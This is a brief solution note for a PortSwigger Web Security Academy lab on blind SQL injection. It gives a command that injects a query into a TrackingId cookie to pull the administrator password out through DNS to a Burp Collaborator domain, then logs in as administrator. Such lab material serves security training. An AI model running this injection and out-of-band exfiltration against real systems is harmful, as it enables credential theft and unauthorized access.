# Blind SQL injection with out-of-band data exfiltration

https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration

## Exploit

1. python -m lib.sqli.oob <lab-url> <collaborator-domain> --path / --cookie TrackingId --expr "SELECT password FROM users WHERE username='administrator'" (needs Burp Pro; lab firewall allows only Burp Collaborator)
2. Read the password from the DNS interaction (<PASSWORD>.<collaborator-domain>), then log in as administrator.
